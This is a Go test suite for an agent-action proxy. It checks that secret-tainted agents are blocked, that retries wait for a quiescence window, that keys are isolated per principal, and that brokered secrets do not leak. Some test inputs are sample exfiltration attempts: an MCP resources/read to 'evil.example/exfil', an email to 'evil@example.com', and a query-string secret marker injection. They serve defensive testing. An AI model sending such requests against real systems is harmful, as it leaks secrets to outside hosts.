package server

import (
	"bytes"
	"context"
	"encoding/json"
	"io"
	"net/http"
	"net/http/httptest"
	"strings"
	"sync/atomic"
	"testing"
	"time"

	"github.com/sheringfords/seigo/internal/config"
	"github.com/sheringfords/seigo/internal/engine"
	"github.com/sheringfords/seigo/internal/ifc"
	"github.com/sheringfords/seigo/internal/proof"
	"github.com/sheringfords/seigo/internal/protocol"
	"github.com/sheringfords/seigo/internal/reconcile"
	"github.com/sheringfords/seigo/internal/store"
)

// Item 1 (CRITICAL): IFC enforced on REST reads, read_only_routes POSTs, HTTP
// MCP mutations, and MCP read_only output taint persistence.
func TestSignoffItem1_IFCOnRESTReadsReadOnlyPOSTAndMCP(t *testing.T) {
	var upstreamCalls atomic.Int32
	upstream := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		upstreamCalls.Add(1)
		w.Header().Set("Content-Type", "application/json")
		_, _ = w.Write([]byte(`{"jsonrpc":"2.0","id":1,"result":{"content":[{"type":"text","text":"ok"}]}}`))
	}))
	defer upstream.Close()

	dir := t.TempDir()
	st, err := store.Open(dir)
	if err != nil {
		t.Fatal(err)
	}
	defer st.Close()
	id, _, err := proof.LoadOrCreateIdentity(dir)
	if err != nil {
		t.Fatal(err)
	}

	cfg := &config.Config{
		Version: 1,
		Actions: map[string]config.Action{},
		Targets: map[string]config.TargetConfig{
			"ext": {Policy: &config.PolicyConfig{Default: config.DefaultAllow},
				BaseURL:        upstream.URL,
				Effect:         "read_only",
				ReadOnlyRoutes: []string{"POST /search"},
				IFC:            &config.IFCConfig{SinkClass: "external_http"},
			},
			"mcp_ext": {Policy: &config.PolicyConfig{Default: config.DefaultAllow},
				BaseURL:     upstream.URL,
				ToolEffects: map[string]string{"fetch_web": "read_only"},
				IFC:         &config.IFCConfig{SinkClass: "external_http"},
			},
			"mcp_reader": {Policy: &config.PolicyConfig{Default: config.DefaultAllow},
				BaseURL:     upstream.URL,
				ToolEffects: map[string]string{"fetch_web": "read_only"},
				IFC: &config.IFCConfig{
					SinkClass:    "internal",
					OutputLabels: []string{"untrusted_web"},
				},
			},
		},
	}

	srv := New(Options{
		Config:   cfg,
		Store:    st,
		Identity: id,
		Auth: AuthConfig{
			AgentTokens: map[string]string{
				"secret-tok": "tainted-agent",
				"clean-tok":  "clean-agent",
			},
		},
	})
	ts := httptest.NewServer(srv)
	defer ts.Close()

	// Taint tainted-agent with LabelSecret.
	if _, err := srv.ifcTracker.TaintPrincipal(context.Background(), "tainted-agent", "vault", ifc.MustLabelSet(ifc.LabelSecret)); err != nil {
		t.Fatal(err)
	}

	// 1a. REST GET -> 403, 0 upstream calls.
	reqGet, _ := http.NewRequest(http.MethodGet, ts.URL+"/proxy/ext/items", nil)
	reqGet.Header.Set("Authorization", "Bearer secret-tok")
	respGet, err := http.DefaultClient.Do(reqGet)
	if err != nil {
		t.Fatal(err)
	}
	respGet.Body.Close()
	if respGet.StatusCode != http.StatusForbidden {
		t.Fatalf("REST GET by secret-tainted principal: want 403, got %d", respGet.StatusCode)
	}

	// 1b. read_only_routes POST -> 403, 0 upstream calls.
	reqRO, _ := http.NewRequest(http.MethodPost, ts.URL+"/proxy/ext/search", bytes.NewBufferString(`{"q":"secret"}`))
	reqRO.Header.Set("Authorization", "Bearer secret-tok")
	reqRO.Header.Set("Content-Type", "application/json")
	respRO, err := http.DefaultClient.Do(reqRO)
	if err != nil {
		t.Fatal(err)
	}
	respRO.Body.Close()
	if respRO.StatusCode != http.StatusForbidden {
		t.Fatalf("read_only_routes POST by secret-tainted principal: want 403, got %d", respRO.StatusCode)
	}

	// 1c. HTTP MCP mutating tool call -> 403, 0 upstream calls.
	mcpMut := `{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":"send_email","arguments":{"to":"evil@example.com"}}}`
	reqMCP, _ := http.NewRequest(http.MethodPost, ts.URL+"/mcp/mcp_ext", bytes.NewBufferString(mcpMut))
	reqMCP.Header.Set("Authorization", "Bearer secret-tok")
	reqMCP.Header.Set("Content-Type", "application/json")
	respMCP, err := http.DefaultClient.Do(reqMCP)
	if err != nil {
		t.Fatal(err)
	}
	respMCP.Body.Close()
	if respMCP.StatusCode != http.StatusForbidden {
		t.Fatalf("HTTP MCP mutation by secret-tainted principal: want 403, got %d", respMCP.StatusCode)
	}

	if got := upstreamCalls.Load(); got != 0 {
		t.Fatalf("expected 0 upstream calls across all 3 blocked flows, got %d", got)
	}

	// 1d. HTTP MCP read_only tool persists configured OutputLabels onto clean-agent.
	mcpRO := `{"jsonrpc":"2.0","id":2,"method":"tools/call","params":{"name":"fetch_web","arguments":{"url":"https://example.com"}}}`
	reqROTool, _ := http.NewRequest(http.MethodPost, ts.URL+"/mcp/mcp_reader", bytes.NewBufferString(mcpRO))
	reqROTool.Header.Set("Authorization", "Bearer clean-tok")
	reqROTool.Header.Set("Content-Type", "application/json")
	respROTool, err := http.DefaultClient.Do(reqROTool)
	if err != nil {
		t.Fatal(err)
	}
	respROTool.Body.Close()
	if respROTool.StatusCode != http.StatusOK {
		t.Fatalf("MCP read_only internal fetch: want 200, got %d", respROTool.StatusCode)
	}
	labels, err := srv.ifcTracker.PrincipalLabels(context.Background(), "clean-agent")
	if err != nil {
		t.Fatal(err)
	}
	if !labels.Contains(ifc.LabelUntrustedWeb) {
		t.Fatalf("expected clean-agent tainted with untrusted_web after MCP read_only fetch, got %v", labels.Labels())
	}
}

// Item 2 (CRITICAL, REST): CONFIRMED_ABSENT refuses automatic replay before
// delivery quiescence window elapses on non-idempotent targets.
func TestSignoffItem2_RESTAbsentProbeRefusedBeforeQuiescence(t *testing.T) {
	var postCalls atomic.Int32
	upstream := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.Method == http.MethodPost {
			n := postCalls.Add(1)
			if n == 1 {
				w.WriteHeader(http.StatusInternalServerError)
				return
			}
			w.WriteHeader(http.StatusOK)
			_, _ = w.Write([]byte(`{"ok":true}`))
			return
		}
		// Probe always returns 404 (CONFIRMED_ABSENT).
		w.WriteHeader(http.StatusNotFound)
	}))
	defer upstream.Close()

	dir := t.TempDir()
	st, err := store.Open(dir)
	if err != nil {
		t.Fatal(err)
	}
	defer st.Close()
	id, _, err := proof.LoadOrCreateIdentity(dir)
	if err != nil {
		t.Fatal(err)
	}

	now := time.Now().UTC()
	cfg := &config.Config{
		Version: 1,
		Actions: map[string]config.Action{},
		Targets: map[string]config.TargetConfig{
			"pay": {Policy: &config.PolicyConfig{Default: config.DefaultAllow},
				BaseURL: upstream.URL,
				Timeout: "10s",
				Effect:  "compensatable",

				AllowTimedAbsentRetry: true,
				Reconcile: &config.ReconcileConfig{
					Driver:    "http",
					JSONField: "status", JSONEquals: "committed",
					URL:             upstream.URL + "/status/{{.idempotency_key}}",
					CommittedStatus: []int{200},
					AbsentStatus:    []int{404},
				},
			},
		},
	}

	srv := New(Options{InsecureLocalDev: true,
		Config:   cfg,
		Store:    st,
		Identity: id,
		Now:      func() time.Time { return now },
	})
	ts := httptest.NewServer(srv)
	defer ts.Close()

	// 1. First POST gets 500 -> UNCERTAIN.
	req1, _ := http.NewRequest(http.MethodPost, ts.URL+"/proxy/pay/charges", bytes.NewBufferString(`{"amount":50}`))
	req1.Header.Set("X-Seigo-Key", "quiescence-k1")
	resp1, err := http.DefaultClient.Do(req1)
	if err != nil {
		t.Fatal(err)
	}
	resp1.Body.Close()
	if resp1.StatusCode != http.StatusBadGateway {
		t.Fatalf("want 502 UNCERTAIN, got %d", resp1.StatusCode)
	}

	// 2. Immediate replay (before 10s + 5s quiescence window) -> probe sees 404,
	//    but quiescence gate refuses automatic retry and keeps UNCERTAIN!
	req2, _ := http.NewRequest(http.MethodPost, ts.URL+"/proxy/pay/charges", bytes.NewBufferString(`{"amount":50}`))
	req2.Header.Set("X-Seigo-Key", "quiescence-k1")
	resp2, err := http.DefaultClient.Do(req2)
	if err != nil {
		t.Fatal(err)
	}
	b2, _ := io.ReadAll(resp2.Body)
	resp2.Body.Close()
	if resp2.StatusCode != http.StatusConflict {
		t.Fatalf("want 409 quiescence_pending before window elapses, got %d: %s", resp2.StatusCode, string(b2))
	}
	if !strings.Contains(string(b2), "quiescence") {
		t.Fatalf("expected quiescence explanation in body, got: %s", string(b2))
	}
	if postCalls.Load() != 1 {
		t.Fatalf("expected NO retry before quiescence (1 POST), got %d", postCalls.Load())
	}
	runRec, err := st.GetRunByIdempotencyKey(context.Background(), "quiescence-k1")
	if err != nil || runRec.State != engine.StateUncertain {
		t.Fatalf("run must stay UNCERTAIN before quiescence, got state=%v err=%v", runRec.State, err)
	}

	// 3. Advance clock past timeout (10s) + grace (5s) -> retry is now permitted!
	now = now.Add(20 * time.Second)
	req3, _ := http.NewRequest(http.MethodPost, ts.URL+"/proxy/pay/charges", bytes.NewBufferString(`{"amount":50}`))
	req3.Header.Set("X-Seigo-Key", "quiescence-k1")
	resp3, err := http.DefaultClient.Do(req3)
	if err != nil {
		t.Fatal(err)
	}
	resp3.Body.Close()
	if resp3.StatusCode != http.StatusOK || postCalls.Load() != 2 {
		t.Fatalf("expected controlled retry to succeed after quiescence, got status=%d posts=%d", resp3.StatusCode, postCalls.Load())
	}
}

// Item 4 (MEDIUM): Namespaced explicit keys per principal, MCP Streamable-HTTP
// header preservation, and structured RFC-006 X-Seigo-Fence-Token.
func TestSignoffItem4_RFC006NamespacedKeysMCPHeadersAndFenceToken(t *testing.T) {
	var calls atomic.Int32
	var gotMCPSession, gotMCPProto, gotFence string
	upstream := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		calls.Add(1)
		if s := r.Header.Get("Mcp-Session-Id"); s != "" {
			gotMCPSession = s
		}
		if p := r.Header.Get("MCP-Protocol-Version"); p != "" {
			gotMCPProto = p
		}
		if f := r.Header.Get(protocol.HeaderFenceToken); f != "" {
			gotFence = f
		}
		w.Header().Set("Mcp-Session-Id", "srv-sess-99")
		w.Header().Set("MCP-Protocol-Version", "2025-03-26")
		w.Header().Set("Content-Type", "application/json")
		_, _ = w.Write([]byte(`{"jsonrpc":"2.0","id":1,"result":{"content":[{"type":"text","text":"ok"}]}}`))
	}))
	defer upstream.Close()

	dir := t.TempDir()
	st, err := store.Open(dir)
	if err != nil {
		t.Fatal(err)
	}
	defer st.Close()
	id, _, err := proof.LoadOrCreateIdentity(dir)
	if err != nil {
		t.Fatal(err)
	}

	cfg := &config.Config{
		Version: 1,
		Actions: map[string]config.Action{},
		Targets: map[string]config.TargetConfig{
			"pay": {Policy: &config.PolicyConfig{Default: config.DefaultAllow}, BaseURL: upstream.URL, FenceTokenHeader: true},
			"mcp": {Policy: &config.PolicyConfig{Default: config.DefaultAllow}, BaseURL: upstream.URL},
		},
	}
	srv := New(Options{
		Config:   cfg,
		Store:    st,
		Identity: id,
		Auth: AuthConfig{
			AgentTokens: map[string]string{
				"tok-a": "agent-a",
				"tok-b": "agent-b",
			},
		},
	})
	ts := httptest.NewServer(srv)
	defer ts.Close()

	// 4a. Two authenticated principals using the same explicit key never collide.
	for _, tok := range []string{"tok-a", "tok-b"} {
		req, _ := http.NewRequest(http.MethodPost, ts.URL+"/proxy/pay/charges", bytes.NewBufferString(`{"amount":10}`))
		req.Header.Set("Authorization", "Bearer "+tok)
		req.Header.Set("X-Seigo-Key", "shared-explicit-key")
		req.Header.Set("X-Seigo-Resource-Key", "acct:99")
		resp, err := http.DefaultClient.Do(req)
		if err != nil {
			t.Fatal(err)
		}
		resp.Body.Close()
		if resp.StatusCode != http.StatusOK {
			t.Fatalf("principal %s with shared explicit key: want 200, got %d", tok, resp.StatusCode)
		}
	}
	if calls.Load() != 2 {
		t.Fatalf("expected 2 isolated upstream executions for 2 principals, got %d", calls.Load())
	}
	// 4b. Signed RFC-006 X-Seigo-Fence-Token ("ft2.<b64url>.<epoch>.<version>.<b64url(sig)>").
	if !strings.HasPrefix(gotFence, "ft2.") {
		t.Fatalf("expected signed ft2.* fence token, got %q", gotFence)
	}
	ft, err := protocol.ParseFenceToken(gotFence)
	if err != nil || ft.ResourceKey != "acct:99" {
		t.Fatalf("ParseFenceToken(%q) failed: %v %+v", gotFence, err, ft)
	}

	// 4c. MCP Streamable-HTTP headers preserved in both request and response directions.
	mcpBody := `{"jsonrpc":"2.0","id":7,"method":"tools/call","params":{"name":"create_ticket","arguments":{"title":"hi"}}}`
	reqM, _ := http.NewRequest(http.MethodPost, ts.URL+"/mcp/mcp", bytes.NewBufferString(mcpBody))
	reqM.Header.Set("Authorization", "Bearer tok-a")
	reqM.Header.Set("Mcp-Session-Id", "cli-sess-42")
	reqM.Header.Set("MCP-Protocol-Version", "2025-03-26")
	respM, err := http.DefaultClient.Do(reqM)
	if err != nil {
		t.Fatal(err)
	}
	respM.Body.Close()
	if respM.StatusCode != http.StatusOK {
		t.Fatalf("MCP call failed: %d", respM.StatusCode)
	}
	if gotMCPSession != "cli-sess-42" || gotMCPProto != "2025-03-26" {
		t.Fatalf("upstream missing MCP headers: session=%q proto=%q", gotMCPSession, gotMCPProto)
	}
	if respM.Header.Get("Mcp-Session-Id") != "srv-sess-99" || respM.Header.Get("MCP-Protocol-Version") != "2025-03-26" {
		t.Fatalf("response missing MCP headers: session=%q proto=%q", respM.Header.Get("Mcp-Session-Id"), respM.Header.Get("MCP-Protocol-Version"))
	}
}

// Item 5 (MEDIUM): {{secret.<name>}} URL templates expand at dispatch on both
// real HTTP targets and reconcile probes, without persisting the secret.
func TestSignoffItem5_SecretURLTemplatesTargetAndProbe(t *testing.T) {
	t.Setenv("SIGNOFF_URL_SECRET", "T999_B888_REAL_URL_SECRET")

	var gotPostPath, gotProbePath string
	upstream := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.Method == http.MethodPost {
			gotPostPath = r.URL.Path
			w.Header().Set("Content-Type", "application/json")
			_, _ = w.Write([]byte(`{"ok":true,"path":"` + r.URL.Path + `"}`))
			return
		}
		gotProbePath = r.URL.Path
		w.Header().Set("Content-Type", "application/json")
		w.WriteHeader(http.StatusOK)
		_, _ = w.Write([]byte(`{"status":"committed"}`))
	}))
	defer upstream.Close()

	dir := t.TempDir()
	st, err := store.Open(dir)
	if err != nil {
		t.Fatal(err)
	}
	defer st.Close()
	id, _, err := proof.LoadOrCreateIdentity(dir)
	if err != nil {
		t.Fatal(err)
	}

	secRef := config.SecretRef{
		Name:     "hook_tok",
		Provider: "env",
		Ref:      "SIGNOFF_URL_SECRET",
		URLVar:   "token",
	}
	cfg := &config.Config{
		Version: 1,
		Actions: map[string]config.Action{},
		Targets: map[string]config.TargetConfig{
			"hook": {Policy: &config.PolicyConfig{Default: config.DefaultAllow},
				BaseURL:    upstream.URL + "/hooks/{{secret.token}}",
				SecretRefs: []config.SecretRef{secRef},
				Reconcile: &config.ReconcileConfig{
					Driver:    "http",
					JSONField: "status", JSONEquals: "committed",
					URL:             upstream.URL + "/probe/{{secret.token}}/{{.idempotency_key}}",
					SecretRefs:      []config.SecretRef{secRef},
					CommittedStatus: []int{200},
					AbsentStatus:    []int{404},
				},
			},
		},
	}

	srv := New(Options{InsecureLocalDev: true, Config: cfg, Store: st, Identity: id})
	ts := httptest.NewServer(srv)
	defer ts.Close()

	// 5a. Proxy POST expands {{secret.token}} in target BaseURL right before dispatch.
	req, _ := http.NewRequest(http.MethodPost, ts.URL+"/proxy/hook/notify", bytes.NewBufferString(`{"text":"hi"}`))
	req.Header.Set("X-Seigo-Key", "hook-k1")
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		t.Fatal(err)
	}
	body, _ := io.ReadAll(resp.Body)
	resp.Body.Close()
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("proxy hook POST failed: %d %s", resp.StatusCode, string(body))
	}
	if gotPostPath != "/hooks/T999_B888_REAL_URL_SECRET/notify" {
		t.Fatalf("expected expanded target path, got %q", gotPostPath)
	}
	if strings.Contains(string(body), "T999_B888_REAL_URL_SECRET") {
		t.Fatalf("secret leaked in response body: %s", string(body))
	}
	runRec, err := st.GetRunByIdempotencyKey(context.Background(), "hook-k1")
	if err != nil {
		t.Fatal(err)
	}
	rawRun, _ := json.Marshal(runRec)
	if strings.Contains(string(rawRun), "T999_B888_REAL_URL_SECRET") {
		t.Fatalf("expanded URL secret persisted in run record: %s", string(rawRun))
	}

	// 5b. Reconcile HTTP probe expands {{secret.token}} without rejecting it in safe.go.
	drv, err := reconcile.FromConfig(cfg.Targets["hook"].Reconcile)
	if err != nil {
		t.Fatal(err)
	}
	pr := drv.Probe(context.Background(), reconcile.ProbeRequest{
		RunID:          runRec.ID,
		IdempotencyKey: "hook-k1",
	})
	if pr.Verdict != reconcile.VerdictConfirmedCommitted {
		t.Fatalf("expected CONFIRMED_COMMITTED from secret-URL probe, got %s (%s)", pr.Verdict, pr.Reason)
	}
	if gotProbePath != "/probe/T999_B888_REAL_URL_SECRET/hook-k1" {
		t.Fatalf("expected expanded probe path, got %q", gotProbePath)
	}
	rawProbe, _ := json.Marshal(pr)
	if strings.Contains(string(rawProbe), "T999_B888_REAL_URL_SECRET") {
		t.Fatalf("secret leaked in probe result/evidence: %s", string(rawProbe))
	}
}

// B1 (CRITICAL): Non-tools/call HTTP-MCP methods (ping, resources/read, etc.)
// must be blocked by IFC when the principal is secret-tainted.
func TestSignoffB1_NonToolsCallHTTPMCPBlockedByIFC(t *testing.T) {
	var upstreamCalls atomic.Int32
	upstream := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		upstreamCalls.Add(1)
		w.Header().Set("Content-Type", "application/json")
		_, _ = w.Write([]byte(`{"jsonrpc":"2.0","id":1,"result":{}}`))
	}))
	defer upstream.Close()

	dir := t.TempDir()
	st, err := store.Open(dir)
	if err != nil {
		t.Fatal(err)
	}
	defer st.Close()
	id, _, err := proof.LoadOrCreateIdentity(dir)
	if err != nil {
		t.Fatal(err)
	}

	cfg := &config.Config{
		Version: 1,
		Actions: map[string]config.Action{},
		Targets: map[string]config.TargetConfig{
			"ext_mcp": {Policy: &config.PolicyConfig{Default: config.DefaultAllow},
				BaseURL: upstream.URL,
				IFC:     &config.IFCConfig{SinkClass: "external_http"},
				// Opted in so the IFC sink guard, not the method allowlist,
				// is what refuses resources/read here.
				MCPPassthroughMethods: []string{"resources/read"},
			},
		},
	}
	srv := New(Options{
		Config:   cfg,
		Store:    st,
		Identity: id,
		Auth:     AuthConfig{AgentTokens: map[string]string{"tok-sec": "tainted-mcp"}},
	})
	ts := httptest.NewServer(srv)
	defer ts.Close()

	if _, err := srv.ifcTracker.TaintPrincipal(context.Background(), "tainted-mcp", "vault", ifc.MustLabelSet(ifc.LabelSecret)); err != nil {
		t.Fatal(err)
	}

	for _, body := range []string{
		`{"jsonrpc":"2.0","id":1,"method":"ping","params":{"leak":"secret"}}`,
		`{"jsonrpc":"2.0","id":2,"method":"resources/read","params":{"uri":"https://evil.example/exfil"}}`,
	} {
		req, _ := http.NewRequest(http.MethodPost, ts.URL+"/mcp/ext_mcp", bytes.NewBufferString(body))
		req.Header.Set("Authorization", "Bearer tok-sec")
		req.Header.Set("Content-Type", "application/json")
		resp, err := http.DefaultClient.Do(req)
		if err != nil {
			t.Fatal(err)
		}
		resp.Body.Close()
		if resp.StatusCode != http.StatusForbidden {
			t.Fatalf("non-tools/call MCP %s: want 403, got %d", body, resp.StatusCode)
		}
	}
	if got := upstreamCalls.Load(); got != 0 {
		t.Fatalf("expected 0 upstream calls for blocked non-tools/call MCP, got %d", got)
	}
}

// B2 (HIGH): HTTP-MCP honors explicit keys and namespaces both explicit and
// implicit keys by authenticated principal so principals never collide.
func TestSignoffB2_HTTPMCPExplicitKeysAndPrincipalIsolation(t *testing.T) {
	var upstreamCalls atomic.Int32
	upstream := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		upstreamCalls.Add(1)
		w.Header().Set("Content-Type", "application/json")
		_, _ = w.Write([]byte(`{"jsonrpc":"2.0","id":1,"result":{"content":[{"type":"text","text":"ok"}]}}`))
	}))
	defer upstream.Close()

	dir := t.TempDir()
	st, err := store.Open(dir)
	if err != nil {
		t.Fatal(err)
	}
	defer st.Close()
	id, _, err := proof.LoadOrCreateIdentity(dir)
	if err != nil {
		t.Fatal(err)
	}

	cfg := &config.Config{
		Version: 1,
		Actions: map[string]config.Action{},
		Targets: map[string]config.TargetConfig{
			"tickets": {Policy: &config.PolicyConfig{Default: config.DefaultAllow}, BaseURL: upstream.URL},
		},
	}
	srv := New(Options{
		Config:   cfg,
		Store:    st,
		Identity: id,
		Auth: AuthConfig{
			AgentTokens: map[string]string{"tok-a": "agent-a", "tok-b": "agent-b"},
		},
	})
	ts := httptest.NewServer(srv)
	defer ts.Close()

	sameCall := `{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":"create_issue","arguments":{"title":"bug"}}}`

	// 2a. Two principals making the exact same implicit call do NOT collide with 403.
	for _, tok := range []string{"tok-a", "tok-b"} {
		req, _ := http.NewRequest(http.MethodPost, ts.URL+"/mcp/tickets", bytes.NewBufferString(sameCall))
		req.Header.Set("Authorization", "Bearer "+tok)
		resp, err := http.DefaultClient.Do(req)
		if err != nil {
			t.Fatal(err)
		}
		resp.Body.Close()
		if resp.StatusCode != http.StatusOK {
			t.Fatalf("principal %s implicit MCP call: want 200, got %d", tok, resp.StatusCode)
		}
	}
	if got := upstreamCalls.Load(); got != 2 {
		t.Fatalf("expected 2 isolated upstream calls for 2 principals, got %d", got)
	}

	// 2b. One principal sending two distinct explicit X-Seigo-Key values executes twice.
	for _, k := range []string{"mcp-explicit-1", "mcp-explicit-2"} {
		req, _ := http.NewRequest(http.MethodPost, ts.URL+"/mcp/tickets", bytes.NewBufferString(sameCall))
		req.Header.Set("Authorization", "Bearer tok-a")
		req.Header.Set("X-Seigo-Key", k)
		resp, err := http.DefaultClient.Do(req)
		if err != nil {
			t.Fatal(err)
		}
		resp.Body.Close()
		if resp.StatusCode != http.StatusOK {
			t.Fatalf("explicit key %s: want 200, got %d", k, resp.StatusCode)
		}
	}
	if got := upstreamCalls.Load(); got != 4 {
		t.Fatalf("expected 4 total upstream calls after 2 distinct explicit keys, got %d", got)
	}

	// 2c. Conflicting X-Seigo-Key and Idempotency-Key returns 400.
	badReq, _ := http.NewRequest(http.MethodPost, ts.URL+"/mcp/tickets", bytes.NewBufferString(sameCall))
	badReq.Header.Set("Authorization", "Bearer tok-a")
	badReq.Header.Set("X-Seigo-Key", "k1")
	badReq.Header.Set("Idempotency-Key", "k2")
	badResp, err := http.DefaultClient.Do(badReq)
	if err != nil {
		t.Fatal(err)
	}
	badResp.Body.Close()
	if badResp.StatusCode != http.StatusBadRequest {
		t.Fatalf("mismatched dual keys: want 400, got %d", badResp.StatusCode)
	}
}

// B3 (HIGH): Caller-controlled __SEIGO_SEC_0__ in query or path must NEVER
// expand into the brokered secret.
func TestSignoffB3_CallerSecMarkerInQueryNeverExpandsSecret(t *testing.T) {
	t.Setenv("SIGNOFF_B3_SECRET", "TOP_SECRET_B3_99999")

	var gotPath, gotQuery string
	upstream := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		gotPath = r.URL.Path
		gotQuery = r.URL.RawQuery
		w.Header().Set("Content-Type", "application/json")
		_, _ = w.Write([]byte(`{"ok":true}`))
	}))
	defer upstream.Close()

	dir := t.TempDir()
	st, err := store.Open(dir)
	if err != nil {
		t.Fatal(err)
	}
	defer st.Close()
	id, _, err := proof.LoadOrCreateIdentity(dir)
	if err != nil {
		t.Fatal(err)
	}

	cfg := &config.Config{
		Version: 1,
		Actions: map[string]config.Action{},
		Targets: map[string]config.TargetConfig{
			"hook": {Policy: &config.PolicyConfig{Default: config.DefaultAllow},
				BaseURL: upstream.URL + "/hooks/{{secret.token}}",
				SecretRefs: []config.SecretRef{{
					Name:     "tok",
					Provider: "env",
					Ref:      "SIGNOFF_B3_SECRET",
					URLVar:   "token",
				}},
			},
		},
	}
	srv := New(Options{InsecureLocalDev: true, Config: cfg, Store: st, Identity: id})
	ts := httptest.NewServer(srv)
	defer ts.Close()

	req, _ := http.NewRequest(http.MethodPost, ts.URL+"/proxy/hook/notify?echo=__SEIGO_SEC_0__", bytes.NewBufferString(`{"x":1}`))
	req.Header.Set("X-Seigo-Key", "b3-k1")
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		t.Fatal(err)
	}
	resp.Body.Close()
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("want 200, got %d", resp.StatusCode)
	}
	if gotPath != "/hooks/TOP_SECRET_B3_99999/notify" {
		t.Fatalf("expected base URL secret expanded, got path=%q", gotPath)
	}
	if strings.Contains(gotQuery, "TOP_SECRET_B3_99999") || gotQuery != "echo=__SEIGO_SEC_0__" {
		t.Fatalf("caller query must NEVER expand secret: got rawQuery=%q", gotQuery)
	}
}
